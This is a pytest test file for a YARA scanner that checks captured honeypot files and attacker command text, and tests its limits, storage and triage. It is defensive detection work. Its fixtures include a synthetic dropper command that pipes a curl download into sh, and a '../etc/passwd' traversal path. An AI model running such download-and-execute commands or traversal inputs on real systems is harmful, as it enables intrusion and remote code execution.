"""YARA rules on captured files (agents/yaramatch.py) and their place in the match stage,
the store, triage and the console. Synthetic rules and files, documentation addresses only."""

from __future__ import annotations

import datetime
import hashlib
import json
import logging
import os
import sqlite3
import time
import uuid
from pathlib import Path

import pytest
import ui_fixture
from agent_fakes import T0, trap_event, write_log
from test_triage_feeds import LATER, ftp_upload

from agents import rulematch, sigmamatch, yaramatch
from agents.rulematch import MatchReader, RulesSettings, store_path
from agents.triage import digest, load_records, run_triage
from agents.yaramatch import Limits, YaraRules

SRC = "198.51.100.23"
OTHER = "203.0.113.40"


# ---- helpers -------------------------------------------------------------------------------

def rule(name: str, strings: str = "", condition: str = "true", meta: str = "",
         head: str = "") -> str:
    parts = [head, f"rule {name} {{"]
    if meta:
        parts.append(f"  meta:\n{meta}")
    if strings:
        parts.append(f"  strings:\n{strings}")
    parts.append(f"  condition:\n    {condition}\n}}\n")
    return "\n".join(p for p in parts if p)


DROPPER = rule(
    "Example_Dropper",
    strings='    $text = "example-dropper-v1"\n'
            "    $hex = { 4D 5A ?? 00 [2-4] 50 45 }\n"
            r"    $re = /curl -s https?:\/\/[a-z0-9.]{1,64}\/payload/" + "\n",
    condition="$text and ($hex or $re)",
    meta='    title = "Example dropper script"\n    author = "Example Author"\n'
         '    severity = "high"\n    mitre_attack = "T1105, t1059.004"\n'
         '    reference = "https://example.com/rules"\n')

MATCHING = b"#!/bin/sh\n# example-dropper-v1\ncurl -s http://example.com/payload | sh\n"
CLEAN = b"#!/bin/sh\necho hello\n"


def compiled(*texts, limits: Limits | None = None, source_id: str = "test-yara",
             room: int | None = None, **kw):
    limits = limits or Limits()
    files = [(f"{hashlib.sha256(t if isinstance(t, bytes) else t.encode()).hexdigest()[:32]}"
              ".yar", t if isinstance(t, bytes) else t.encode()) for t in texts]
    return yaramatch.compile_source(source_id, files, limits,
                                    limits.max_rules if room is None else room, **kw)


def ruleset(*texts, limits: Limits | None = None, source_id: str = "test-yara") -> YaraRules:
    limits = limits or Limits()
    return YaraRules([compiled(*texts, limits=limits, source_id=source_id)], limits)


def put_capture(qdir: Path, data: bytes, src: str = SRC, stored: str = "2026-11-01T12:00:12Z",
                name: str | None = None) -> str:
    """A file as the quarantine keeps it: <name>.bin and its .bin.json sidecar."""
    qdir.mkdir(parents=True, exist_ok=True)
    sha = hashlib.sha256(data).hexdigest()
    name = name or uuid.uuid4().hex + ".bin"
    (qdir / name).write_bytes(data)
    (qdir / (name + ".json")).write_text(json.dumps(
        {"sha256": sha, "size": len(data), "src": src, "stored_at": stored}))
    return sha


def _stage(tmp_path):
    log = tmp_path / "events.jsonl"
    state = tmp_path / "state"
    state.mkdir(parents=True)
    return log, state, tmp_path / "quarantine"


def _settings(qdir, **kw) -> RulesSettings:
    return RulesSettings(enabled=True, quarantine_dir=qdir, **kw)


def _no_sigma() -> sigmamatch.SigmaRules:
    return sigmamatch.SigmaRules([])


def _yara_rows(state) -> list[tuple]:
    con = sqlite3.connect(store_path(state))
    try:
        return con.execute("SELECT source_id, rule_id, kind, format, sha256, session, src_ip "
                           "FROM matches WHERE format = 'yara' ORDER BY rule_id, kind").fetchall()
    finally:
        con.close()


def _scans(state) -> list[tuple]:
    con = sqlite3.connect(store_path(state))
    try:
        return con.execute("SELECT sha256, status FROM yara_scans ORDER BY sha256").fetchall()
    finally:
        con.close()


# ---- compiling and matching --------------------------------------------------------------

def test_text_hex_and_regex_strings_and_what_a_match_keeps():
    rules = ruleset(DROPPER)
    assert rules.rule_count == 1
    found, complete = rules.scan(MATCHING)
    assert complete
    (meta,) = found
    assert meta == sigmamatch.RuleMeta(
        source_id="test-yara", rule_id="Example_Dropper", title="Example dropper script",
        author="Example Author", level="high", techniques=("T1105", "T1059.004"))
    assert rules.scan(CLEAN) == ([], True)
    # The hex string alone, with the text, also matches.
    assert rules.scan(b"example-dropper-v1 MZ\x90\x00\x01\x02PE")[0]
    # A file of the wrong shape for the condition does not.
    assert rules.scan(b"curl -s http://example.com/payload")[0] == []


def test_metadata_is_validated_and_bounded():
    noisy = rule("Noisy", condition="true", head="", meta=(
        '    description = "line one\\nline two \\x07 bell"\n'
        f'    author = "{"A" * 500}"\n    level = "SEVERE"\n'
        '    technique = "T99999 and T1190 and not-a-technique"\n'))
    tagged = "rule Tagged : T1027 malware { condition: true }\n"
    plain = "rule Plain { condition: true }\n"
    found, _ = ruleset(noisy, tagged, plain).scan(b"x")
    by_id = {m.rule_id: m for m in found}
    assert by_id["Noisy"].title.isprintable() and "\n" not in by_id["Noisy"].title
    assert len(by_id["Noisy"].author) == sigmamatch.AUTHOR_MAX
    assert by_id["Noisy"].level == "" and by_id["Noisy"].techniques == ("T1190",)
    assert by_id["Tagged"].techniques == ("T1027",)
    assert by_id["Plain"].title == "Plain" and by_id["Plain"].author == ""


def test_each_file_has_its_own_namespace():
    # The same rule name and the same private rule name in two files: both load, and the
    # match is one rule id.
    a = "private rule helper { condition: true }\nrule Shared { condition: helper }\n"
    b = ("private rule helper { condition: false }\n"
         "rule Shared { strings: $s = \"xyz\" condition: $s }\nrule Only_B { condition: true }\n")
    src = compiled(a, b)
    assert src.rule_count == 5 and not src.left_out
    found, _ = YaraRules([src]).scan(b"xyz")
    assert sorted(m.rule_id for m in found) == ["Only_B", "Shared"]


def test_an_include_or_a_refused_module_is_left_out():
    include = 'include "other.yar"\nrule Inc { condition: true }\n'
    modules = ('import "console"\nimport "time"\nimport "pe"\nimport "math"\n'
               'rule Logs { condition: console.log("x") }\n'
               'rule Clock { condition: time.now() > 0 }\n'
               'rule Pe { condition: pe.is_pe }\n'
               'rule Entropy { condition: math.entropy(0, filesize) >= 0 }\n')
    others = ('import "cuckoo"\nimport "vt"\nimport "zip"\nimport "crx"\n'
              'rule Sandbox { condition: cuckoo.network.host(/x/) }\n'
              'rule Kept { condition: true }\n')
    unknown = 'import "magic"\nrule Magic { condition: magic.type() == "x" }\n' \
              'rule Fine { condition: true }\n'
    src = compiled(include, modules, others, unknown)
    assert src.left_out[yaramatch.INCLUDE] == 1
    assert src.left_out[yaramatch.REFUSED_MODULE] == 4      # Logs, Clock, Sandbox, Magic
    found, _ = YaraRules([src]).scan(b"plain bytes")
    assert sorted(m.rule_id for m in found) == ["Entropy", "Fine", "Kept"]
    assert src.rules is not None and set(src.rules.imports()) <= yaramatch.ALLOWED_MODULES


def test_a_module_not_on_the_allow_list_never_loads(monkeypatch):
    # Even a module this check did not see in the text: the compiled set's imports decide.
    monkeypatch.setattr(yaramatch, "imported_modules", lambda text: set())
    src = compiled('import "console"\nrule Logs { condition: console.log("x") }\n'
                   'rule Kept { condition: true }\n')
    assert src.rules is None and src.left_out[yaramatch.REFUSED_MODULE] == 1


def test_files_that_fail_to_compile_are_left_out_and_counted():
    junk = bytes(range(256)) * 8
    syntax = "rule Broken { condition: ( }\n"
    mixed = "rule Good { condition: true }\nrule Bad { condition: $missing }\n"
    src = compiled(junk, syntax, mixed, b"\xff\xfe not utf-8 rule")
    assert src.left_out == {yaramatch.NOT_UTF8: 2, yaramatch.FILE_ERROR: 1,
                            yaramatch.RULE_ERROR: 1}
    assert src.rule_count == 1


def test_a_host_without_the_engine_loses_yara_only(monkeypatch):
    monkeypatch.setattr(yaramatch, "_engine", lambda: None)
    src = compiled(DROPPER)
    assert src.rules is None and src.left_out == {yaramatch.NO_ENGINE: 1}
    assert YaraRules([src]).rule_count == 0


def test_rule_files_are_data(tmp_path):
    # Nothing a rule says reads a file or the host: includes are off, and the modules that
    # could are refused.
    secret = tmp_path / "secret.txt"
    secret.write_text("host secret")
    src = compiled(f'include "{secret}"\nrule A {{ condition: true }}\n')
    assert src.rules is None and src.left_out == {yaramatch.INCLUDE: 1}


# ---- hostile rules -----------------------------------------------------------------------

def test_an_oversized_rule_file_is_left_out():
    limits = Limits(max_file_bytes=2048)
    big = "rule Big { strings: $a = \"" + "a" * 4000 + "\" condition: $a }\n"
    src = compiled(big, "rule Small { condition: true }\n", limits=limits)
    assert src.left_out == {yaramatch.FILE_TOO_LARGE: 1} and src.rule_count == 1


def test_thousands_of_rules_stop_at_the_caps():
    many = "".join(f"rule r{i} {{ condition: false }}\n" for i in range(3000))
    src = compiled(many, many.replace("rule r", "rule s"), many.replace("rule r", "rule t"),
                   limits=Limits(max_rules_per_source=10_000))
    assert src.rule_count == 9000 and not src.left_out
    # The default cap per source is 5,000: a file that would pass it is left out whole.
    src = compiled(many, many.replace("rule r", "rule s"))
    assert src.rule_count == 3000 and src.left_out == {yaramatch.OVER_SOURCE_CAP: 3000}
    # The overall cap: what the sources before it left.
    src = compiled(many, limits=Limits(max_rules=10_000), room=1000)
    assert src.rules is None and src.left_out == {yaramatch.OVER_TOTAL_CAP: 3000}


def test_the_compile_time_bound_keeps_what_compiled():
    ticks = iter(range(0, 10_000, 20))
    src = compiled("rule A { condition: true }\n", "rule B { condition: true }\n",
                   "rule C { condition: true }\n", limits=Limits(compile_time_s=50),
                   clock=lambda: next(ticks))
    assert src.load_cut_short and src.rule_count == 2


def test_a_slow_rule_is_cut_short_by_the_scan_timeout():
    slow = "rule Slow { condition: for all i in (0..filesize) : " \
           "(for all j in (0..filesize) : (uint8(i) != 256)) }\n"
    rules = ruleset(slow, "rule Quick { condition: true }\n", limits=Limits(scan_timeout_s=1))
    began = time.monotonic()
    found, complete = rules.scan(b"\0" * 200_000)
    elapsed = time.monotonic() - began
    assert not complete and rules.stats["timeouts"] == 1
    assert elapsed < 10.0                  # one second's timeout, ten times head room
    # The same scanner is used again after a timeout.
    found, complete = rules.scan(b"")
    assert complete and [m.rule_id for m in found] == ["Quick"]


@pytest.mark.parametrize("condition", ["all of them", "#a0 > 2000000 or all of them"])
def test_many_matches_at_every_offset_are_bounded(condition):
    # Thirty patterns that match every third byte of a 5 MiB file (about 52 million
    # matches; the engine keeps about 42 bytes a match, over 2 GB unbounded). Fast scan
    # tracks none for a condition that needs none, and a count is capped at
    # max_matches_per_pattern. Run in its own process: the engine's memory is native, so
    # the process's peak is what is measured.
    import subprocess
    import sys

    code = (
        "import resource, sys\n"
        "sys.path.insert(0, 'tests')\n"
        "from test_yaramatch import rule, ruleset\n"
        "strings = ''.join(f'    $a{i} = \"{chr(97 + i % 3)}\"\\n' for i in range(30))\n"
        f"r = ruleset(rule('Everywhere', strings=strings, condition={condition!r}))\n"
        "d = b'abc' * (5 * 1024 * 1024 // 3)\n"
        "before = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss\n"
        "found, complete = r.scan(d)\n"
        "after = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss\n"
        "unit = 1 if sys.platform == 'darwin' else 1024\n"
        "print(complete, [m.rule_id for m in found], (after - before) * unit)\n")
    root = Path(__file__).resolve().parents[1]
    out = subprocess.run([sys.executable, "-c", code], cwd=root, capture_output=True,
                         text=True, timeout=120, check=True)
    line = out.stdout.strip()
    assert line.startswith("True ['Everywhere'] "), line + out.stderr
    assert int(line.split()[-1]) < 200 * 1024 * 1024, line     # measured: under 3 MB


# ---- reading captured files --------------------------------------------------------------

def test_captured_files_are_read_only_when_regular_and_whole(tmp_path):
    q = tmp_path / "q"
    sha = put_capture(q, MATCHING, name="a" * 32 + ".bin")
    assert yaramatch.read_captured(q, "a" * 32 + ".bin", sha, 1024) == (MATCHING, "")
    # Over the cap, not a quarantine name, a hash that does not match (cut mid-write).
    assert yaramatch.read_captured(q, "a" * 32 + ".bin", sha, 16) == (None, yaramatch.UNREADABLE)
    assert yaramatch.read_captured(q, "../etc/passwd", sha, 1024)[1] == yaramatch.UNREADABLE
    (q / ("b" * 32 + ".bin")).write_bytes(MATCHING[:20])
    assert yaramatch.read_captured(q, "b" * 32 + ".bin", sha, 1024) == (None, yaramatch.MISMATCH)
    # A link and a FIFO are never followed or waited on.
    target = tmp_path / "outside.bin"
    target.write_bytes(MATCHING)
    os.symlink(target, q / ("c" * 32 + ".bin"))
    assert yaramatch.read_captured(q, "c" * 32 + ".bin", sha, 1024)[1] == yaramatch.UNREADABLE
    os.mkfifo(q / ("d" * 32 + ".bin"))
    began = time.monotonic()
    assert yaramatch.read_captured(q, "d" * 32 + ".bin", sha, 1024)[1] == yaramatch.UNREADABLE
    assert time.monotonic() - began < 10.0
    assert yaramatch.read_captured(q, "e" * 32 + ".bin", sha, 1024)[1] == yaramatch.UNREADABLE


def test_sidecars_that_do_not_validate_are_skipped(tmp_path):
    q = tmp_path / "q"
    sha = put_capture(q, MATCHING)
    (q / ("f" * 32 + ".bin.json")).write_text("{not json")
    (q / ("1" * 32 + ".bin.json")).write_text(json.dumps({"sha256": "XYZ"}))
    (q / "evil.bin.json").write_text(json.dumps({"sha256": sha}))
    (q / ("2" * 32 + ".bin.json")).write_bytes(b"{" + b" " * 10_000 + b"}")
    os.symlink(q / ("f" * 32 + ".bin.json"), q / ("3" * 32 + ".bin.json"))
    index = yaramatch.read_sidecars(q, 100)
    assert list(index) == [sha]
    assert yaramatch.read_sidecars(tmp_path / "missing", 100) == {}


# ---- the stage ---------------------------------------------------------------------------

def test_an_uploaded_file_is_scanned_once_and_stored(tmp_path):
    log, state, q = _stage(tmp_path)
    sha = put_capture(q, MATCHING)
    write_log(log, ftp_upload(ip=SRC, sha=sha))
    rules = ruleset(DROPPER)
    out = rulematch.run(_settings(q), state, log, rules=_no_sigma(), yara_rules=rules, now=LATER)
    assert out["yara"]["files_scanned"] == 1 and out["yara"]["stored"] == 1
    assert out["yara"]["complete"] == 1
    assert _yara_rows(state) == [("test-yara", "Example_Dropper", "file", "yara", sha,
                                  "ftp-1", SRC)]
    assert _scans(state) == [(sha, yaramatch.COMPLETE)]
    # Scanned once: a second run (new lines naming it, a sweep) scans nothing.
    with open(log, "a", encoding="utf-8") as f:
        for e in ftp_upload(ip=OTHER, sha=sha, task="ftp-2", minutes=5):
            f.write(json.dumps(e) + "\n")
    out = rulematch.run(_settings(q), state, log, rules=_no_sigma(), yara_rules=rules, now=LATER)
    assert out["yara"]["files_scanned"] == 0 and len(_yara_rows(state)) == 1
    found = MatchReader(store_path(state)).for_files([sha])
    assert [m["rule_id"] for m in found[sha]] == ["Example_Dropper"]


def test_a_known_sources_upload_is_neither_scanned_by_line_nor_by_sweep(tmp_path):
    from agents import knownsources

    log, state, q = _stage(tmp_path)
    known_sha = put_capture(q, MATCHING, src=SRC)
    plain_sha = put_capture(q, MATCHING + b"# other\n", src=OTHER)
    write_log(log, ftp_upload(ip=SRC, sha=known_sha))
    settings = _settings(q, known=knownsources.from_entries([("scanner", SRC)]))
    out = rulematch.run(settings, state, log, rules=_no_sigma(), yara_rules=ruleset(DROPPER),
                        now=LATER)
    assert out["known_lines"] >= 1 and out["yara"]["files_scanned"] == 1
    assert [(r[4], r[6]) for r in _yara_rows(state)] == [(plain_sha, OTHER)]
    assert known_sha not in {s for s, _ in _scans(state)}


def test_a_changed_rule_set_scans_again_and_replaces_the_rows(tmp_path):
    log, state, q = _stage(tmp_path)
    sha = put_capture(q, MATCHING)
    write_log(log, ftp_upload(ip=SRC, sha=sha))
    rulematch.run(_settings(q), state, log, rules=_no_sigma(), yara_rules=ruleset(DROPPER),
                  now=LATER)
    changed = ruleset(rule("Example_Script", strings='    $s = "#!/bin/sh"', condition="$s"))
    out = rulematch.run(_settings(q), state, log, rules=_no_sigma(), yara_rules=changed,
                        now=LATER)
    assert out["yara"]["files_scanned"] == 1
    assert [r[1] for r in _yara_rows(state)] == ["Example_Script"]


def test_a_rescan_after_a_change_is_bounded_per_run(tmp_path):
    log, state, q = _stage(tmp_path)
    for i in range(5):
        put_capture(q, MATCHING + str(i).encode())
    write_log(log, [])
    s = _settings(q, yara=Limits(max_files_per_run=2))
    counts = [rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=ruleset(DROPPER),
                            now=LATER)["yara"] for _ in range(4)]
    assert [c["files_scanned"] for c in counts] == [2, 2, 1, 0]
    assert counts[0]["left_for_later"] == 3


def test_a_line_waits_when_its_file_has_no_room_this_run(tmp_path):
    log, state, q = _stage(tmp_path)
    shas = [put_capture(q, MATCHING + str(i).encode()) for i in range(3)]
    write_log(log, [e for i, sha in enumerate(shas)
                    for e in ftp_upload(ip=SRC, sha=sha, task=f"ftp-{i}", minutes=i)])
    s = _settings(q, yara=Limits(max_files_per_run=1))
    out = rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=ruleset(DROPPER), now=LATER)
    assert out["more_pending"] and out["lines"] == 3       # the second upload's line waits
    bound = rulematch.triage_bound(state, log)
    assert 0 < bound < log.stat().st_size
    for _ in range(3):
        rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=ruleset(DROPPER), now=LATER)
    assert len(_scans(state)) == 3 and rulematch.triage_bound(state, log) == log.stat().st_size


def test_a_scan_cut_short_is_stored_as_incomplete(tmp_path):
    log, state, q = _stage(tmp_path)
    sha = put_capture(q, b"\0" * 200_000)
    write_log(log, ftp_upload(ip=SRC, sha=sha))
    slow = "rule Slow { condition: for all i in (0..filesize) : " \
           "(for all j in (0..filesize) : (uint8(i) != 256)) }\n"
    rules = ruleset(slow, limits=Limits(scan_timeout_s=1))
    out = rulematch.run(_settings(q, yara=rules.limits), state, log, rules=_no_sigma(),
                        yara_rules=rules, now=LATER)
    assert out["yara"]["incomplete"] == 1
    assert _yara_rows(state) == [("", "", "incomplete", "yara", sha, "ftp-1", SRC)]
    assert _scans(state) == [(sha, yaramatch.INCOMPLETE)]


def test_hostile_files_in_the_quarantine_never_stop_the_stage(tmp_path):
    log, state, q = _stage(tmp_path)
    good = put_capture(q, MATCHING)
    big = put_capture(q, b"A" * 4096)
    # A link and a FIFO under quarantine names, with sidecars naming hashes.
    target = tmp_path / "outside.bin"
    target.write_bytes(MATCHING + b"!")
    link_sha = hashlib.sha256(MATCHING + b"!").hexdigest()
    os.symlink(target, q / ("c" * 32 + ".bin"))
    (q / ("c" * 32 + ".bin.json")).write_text(json.dumps({"sha256": link_sha, "src": SRC}))
    os.mkfifo(q / ("d" * 32 + ".bin"))
    fifo_sha = hashlib.sha256(b"fifo").hexdigest()
    (q / ("d" * 32 + ".bin.json")).write_text(json.dumps({"sha256": fifo_sha, "src": SRC}))
    # Truncated: the sidecar's hash is of more bytes than are there.
    cut_sha = put_capture(q, MATCHING + b"tail", name="e" * 32 + ".bin")
    (q / ("e" * 32 + ".bin")).write_bytes(MATCHING)
    write_log(log, ftp_upload(ip=SRC, sha=link_sha))
    s = _settings(q, yara=Limits(max_scan_bytes=1024))
    out = rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=ruleset(DROPPER), now=LATER)
    assert "error" not in out
    scans = dict(_scans(state))
    assert scans == {good: yaramatch.COMPLETE, big: yaramatch.UNREADABLE,
                     link_sha: yaramatch.UNREADABLE, fifo_sha: yaramatch.UNREADABLE,
                     cut_sha: yaramatch.MISMATCH}
    rows = _yara_rows(state)
    assert [r[4] for r in rows if r[2] == "file"] == [good]
    # Every file not read gets one incomplete row, so its record shows it was not scanned.
    assert sorted(r[4] for r in rows if r[2] == "incomplete") == \
        sorted([big, link_sha, fifo_sha, cut_sha])


def test_yara_alone_runs_and_reports_with_no_sigma_source(tmp_path):
    log, state, q = _stage(tmp_path)
    sha = put_capture(q, MATCHING)
    write_log(log, ftp_upload(ip=SRC, sha=sha))
    rules = ruleset(DROPPER)
    rules.status = [{"source_id": "test-yara", "stale": False, "fetched_at": None,
                     "last_error": False}]
    out = rulematch.run(_settings(q), state, log, rules=_no_sigma(), yara_rules=rules, now=LATER)
    assert out["rules"] == 0 and out["yara"]["stored"] == 1
    st = rulematch.status(_settings(q), state, log, rules=_no_sigma(), yara_rules=rules,
                          now=LATER)
    (src,) = st["sources"]
    assert src["format"] == "yara" and src["rules"] == 1 and src["matches_last_day"] == 1
    assert st["yara_rules"] == 1 and st["files_scanned_last_day"] == {"complete": 1}
    text = rulematch.status_text(st)
    assert "test-yara (yara): 1 loaded from 1 files" in text
    assert "captured files scanned in the last day: 1 (complete: 1)" in text
    # A dry run writes nothing.
    log2, state2, _ = _stage(tmp_path / "dry")
    write_log(log2, ftp_upload(ip=SRC, sha=sha))
    out = rulematch.run(_settings(q), state2, log2, rules=_no_sigma(), yara_rules=rules,
                        now=LATER, dry_run=True)
    assert out["yara"]["files_scanned"] == 1 and not store_path(state2).exists()


def test_no_quarantine_no_file_scans(tmp_path):
    log, state, q = _stage(tmp_path)
    sha = put_capture(q, MATCHING)
    write_log(log, ftp_upload(ip=SRC, sha=sha))
    out = rulematch.run(RulesSettings(enabled=True), state, log, rules=_no_sigma(),
                        yara_rules=ruleset(DROPPER), now=LATER)
    assert out["yara"]["files_scanned"] == 0 and _scans(state) == []
    off = RulesSettings(enabled=True, yara=Limits(scan_events=False))
    out = rulematch.run(off, state, log, rules=_no_sigma(), yara_rules=ruleset(DROPPER),
                        now=LATER)
    assert "yara" not in out


# ---- event text ----------------------------------------------------------------------------

def _command(cmd: str, task: str = "t1", minutes: float = 0.1, ip: str = SRC) -> dict:
    return trap_event("telnet", "command", ip, task, minutes=minutes, data={"input": cmd})


DROPPER_CMD = "echo example-dropper-v1; curl -s http://example.com/payload | sh"


def test_a_command_and_a_request_body_are_scanned_as_text(tmp_path):
    log, state, _ = _stage(tmp_path)
    body = trap_event("http", "command", SRC, "h1", minutes=0.2,
                      data={"method": "POST", "path": "/upload.php",
                            "body": "x=" + DROPPER_CMD})
    write_log(log, [_command(DROPPER_CMD), _command("uname -a", task="t2"), body])
    rules = ruleset(DROPPER, "rule Always { condition: true }\n",
                    "rule Short { condition: filesize < 100 }\n")
    out = rulematch.run(RulesSettings(enabled=True), state, log, rules=_no_sigma(),
                        yara_rules=rules, now=LATER)
    assert out["yara"]["texts"] == 3 and out["yara"]["text_matches"] == 2
    # Only the rule whose strings were found: a condition needing no string never counts.
    assert _yara_rows(state) == [
        ("test-yara", "Example_Dropper", "event", "yara", "", "h1", SRC),
        ("test-yara", "Example_Dropper", "event", "yara", "", "t1", SRC)]
    # A line read again stores nothing new.
    (state / rulematch.CURSOR_FILE).unlink()
    assert not (state / rulematch.TRIAGE_CURSOR_FILE).exists()
    rulematch.run(RulesSettings(enabled=True), state, log, rules=_no_sigma(),
                  yara_rules=rules, now=LATER)
    assert len(_yara_rows(state)) == 2


def test_text_scanning_can_be_turned_off_and_is_bounded(tmp_path):
    log, state, _ = _stage(tmp_path)
    write_log(log, [_command("x" * 5000 + DROPPER_CMD)])
    rules = ruleset(DROPPER)
    out = rulematch.run(RulesSettings(enabled=True), state, log, rules=_no_sigma(),
                        yara_rules=rules, now=LATER)
    # The command is past max_event_chars (and normevent's own cap): not seen.
    assert out["yara"]["text_matches"] == 0
    log2, state2, _ = _stage(tmp_path / "off")
    write_log(log2, [_command(DROPPER_CMD)])
    out = rulematch.run(RulesSettings(enabled=True, yara=Limits(scan_events=False)), state2,
                        log2, rules=_no_sigma(), yara_rules=rules, now=LATER)
    assert "yara" not in out


def test_text_scanning_stops_at_the_run_time_bound(tmp_path, monkeypatch):
    log, state, _ = _stage(tmp_path)
    write_log(log, [_command(DROPPER_CMD, task=f"t{i}", minutes=0.1 + i / 100)
                    for i in range(5)])
    # An injected clock: each reading is a day later, so the run's time bound has passed by
    # the second line, and that line waits for the next call.
    ticks = iter(range(0, 10**9, 86_400))
    monkeypatch.setattr(rulematch.time, "monotonic", lambda: next(ticks))
    out = rulematch.run(RulesSettings(enabled=True), state, log, rules=_no_sigma(),
                        yara_rules=ruleset(DROPPER), now=LATER)
    assert out["lines"] == 1 and out["more_pending"] and out["time_bound"]
    assert out["yara"]["texts"] == 1 and out["yara"]["text_matches"] == 1


def test_a_text_scan_cut_short_is_stored_as_incomplete(tmp_path):
    log, state, _ = _stage(tmp_path)
    write_log(log, [_command("a" * 4000)])
    slow = "rule Slow { strings: $a = \"a\" condition: $a and for all i in (0..filesize) : " \
           "(for all j in (0..filesize) : (for all k in (0..filesize) : (uint8(i) != 256))) }\n"
    rules = ruleset(slow, limits=Limits(event_timeout_s=1))
    began = time.monotonic()
    out = rulematch.run(RulesSettings(enabled=True), state, log, rules=_no_sigma(),
                        yara_rules=rules, now=LATER)
    assert time.monotonic() - began < 10.0
    assert out["yara"]["texts_incomplete"] == 1
    assert _yara_rows(state) == [("", "", "incomplete", "yara", "", "t1", SRC)]


def test_triage_lists_a_text_match_on_the_record(tmp_path):
    tree = ui_fixture.build_tree(tmp_path / "tree")
    log = write_log(tmp_path / "events.jsonl", [_command(DROPPER_CMD)])
    state = tmp_path / "state"
    rulematch.run(RulesSettings(enabled=True), state, log, rules=_no_sigma(),
                  yara_rules=ruleset(DROPPER), now=LATER)
    run_triage(log, tree.reports, None, now=LATER, state_dir=state,
               rule_matches=MatchReader(store_path(state)),
               end_offset=rulematch.triage_bound(state, log))
    (record,) = [r for r in load_records(tree.reports) if r.rule_matches]
    assert [(m.format, m.kind, m.rule_id, m.count) for m in record.rule_matches] == \
        [("yara", "event", "Example_Dropper", 1)]


def test_a_store_from_before_the_sha256_column_is_brought_up_to_date(tmp_path):
    path = tmp_path / "rulematches.sqlite"
    con = sqlite3.connect(path)
    con.executescript("""
CREATE TABLE matches (
    key TEXT PRIMARY KEY,
    source_id TEXT NOT NULL, rule_id TEXT NOT NULL, title TEXT NOT NULL,
    author TEXT NOT NULL, level TEXT NOT NULL, techniques TEXT NOT NULL,
    format TEXT NOT NULL, kind TEXT NOT NULL, time TEXT NOT NULL, ts REAL NOT NULL,
    protocol TEXT NOT NULL, session TEXT NOT NULL, src_ip TEXT NOT NULL,
    src_net TEXT NOT NULL, added REAL NOT NULL
) WITHOUT ROWID;
INSERT INTO matches VALUES ('k1', 'test', '6f1c0c55-3b1f-5f39-9d55-0e3f5d9c1a01', 'Old',
 '', '', '[]', 'sigma', 'event', '2026-11-01T12:00:00+00:00', 1793534400.0, 'telnet',
 'conn0', '192.0.2.10', '192.0.2.10', 1793534400.0);
""")
    con.close()
    scan = yaramatch.FileScan("a" * 64, yaramatch.COMPLETE, [sigmamatch.make_match(
        sigmamatch.RuleMeta("test-yara", "Example_Dropper", "t", "", "", ()),
        {"protocol": "ftp", "session": "s"}, kind="file", fmt="yara", sha256="a" * 64)])
    store = rulematch.MatchStore(path)
    assert store.add_file_scans([scan], "digest", 1793534500.0) == 1
    reader = MatchReader(path)
    assert [m["title"] for m in reader.for_item(["conn0"])] == ["Old"]
    assert [m["rule_id"] for m in reader.for_files(["a" * 64])["a" * 64]] == ["Example_Dropper"]
    assert reader.scanned(["a" * 64, "b" * 64], "digest") == {"a" * 64}


def test_settings_from_config():
    import configparser

    cfg = configparser.ConfigParser()
    cfg.read_string("[rules]\nyara_scan_timeout_s = 2\nyara_max_files_per_run = 9\n"
                    "yara_max_scan_bytes = 2048\n")
    s = RulesSettings.from_config(cfg, "/nonexistent/state", "/nonexistent/det",
                                  quarantine_dir="/srv/q")
    assert s.yara.scan_timeout_s == 2 and s.yara.max_files_per_run == 9
    assert s.yara.max_scan_bytes == 2048 and s.quarantine_dir == Path("/srv/q")
    for bad in ("yara_scan_timeout_s = 0", "yara_max_rules = x"):
        cfg = configparser.ConfigParser()
        cfg.read_string("[rules]\n" + bad + "\n")
        with pytest.raises(rulematch.ConfigError):
            RulesSettings.from_config(cfg, "/nonexistent/state", "/nonexistent/det")


def test_load_reads_the_yara_sources_that_are_on(tmp_path):
    from test_feeds import NOW, FakeTransport, ok, rule_settings, rule_table, rule_zip
    from test_feeds import run as fetch

    from agents.addresses import public_for_tests

    s = rule_settings(tmp_path, catalog=[rule_table(kind="yara")])
    with public_for_tests("198.51.100.0/24", "203.0.113.0/24"):
        out = fetch(s, FakeTransport(ok(rule_zip(
            ("rules/dropper.yar", DROPPER),
            ("rules/console.yar", 'import "console"\nrule L { condition: console.log("x") }\n'),
            ("rules/readme.md", "not a rule")))))
    assert out["feeds"]["rules-src"]["status"] == "fetched", out
    yaramatch._CACHE.clear()
    loaded = yaramatch.load(s, now=NOW)
    assert loaded.rule_count == 1
    (status,) = loaded.source_status()
    assert status == {"source_id": "rules-src", "format": "yara", "rules": 1, "files": 2,
                      "left_out": {yaramatch.REFUSED_MODULE: 1}}
    assert [m.rule_id for m in loaded.scan(MATCHING)[0]] == ["Example_Dropper"]
    compiled_once = yaramatch._CACHE["rules-src"]
    again = yaramatch.load(s, now=NOW)
    assert again.sources[0] is compiled_once and again.set_digest == loaded.set_digest
    # Sigma loading does not see it.
    sigmamatch._CACHE.clear()
    assert sigmamatch.load(s, now=NOW).rule_count == 0


# ---- triage and the console --------------------------------------------------------------

def _triaged(tmp_path, events, q, rules):
    tree = ui_fixture.build_tree(tmp_path / "tree")
    log = write_log(tmp_path / "events.jsonl", events)
    state = tmp_path / "state"
    out = rulematch.run(_settings(q), state, log, rules=_no_sigma(), yara_rules=rules,
                        now=LATER)
    reader = MatchReader(store_path(state))
    run_triage(log, tree.reports, None, now=LATER, state_dir=state, rule_matches=reader,
               end_offset=rulematch.triage_bound(state, log))
    return tree, log, state, out


def test_triage_puts_the_match_on_the_file_and_the_record_of_every_uploader(tmp_path):
    q = tmp_path / "quarantine"
    sha = put_capture(q, MATCHING)
    events = ftp_upload(ip=SRC, sha=sha) + ftp_upload(ip=OTHER, sha=sha, task="ftp-2",
                                                     minutes=0.4)
    tree, *_ = _triaged(tmp_path, events, q, ruleset(DROPPER))
    records = [r for r in load_records(tree.reports) if r.files]
    assert sorted(r.src_ip for r in records) == sorted([OTHER, SRC])
    for r in records:
        (f,) = [f for f in r.files if f.sha256 == sha]
        assert [(m.format, m.kind, m.rule_id, m.author) for m in f.rule_matches] == \
            [("yara", "file", "Example_Dropper", "Example Author")]
        assert [(m.format, m.kind, m.rule_id) for m in r.rule_matches] == \
            [("yara", "file", "Example_Dropper")]
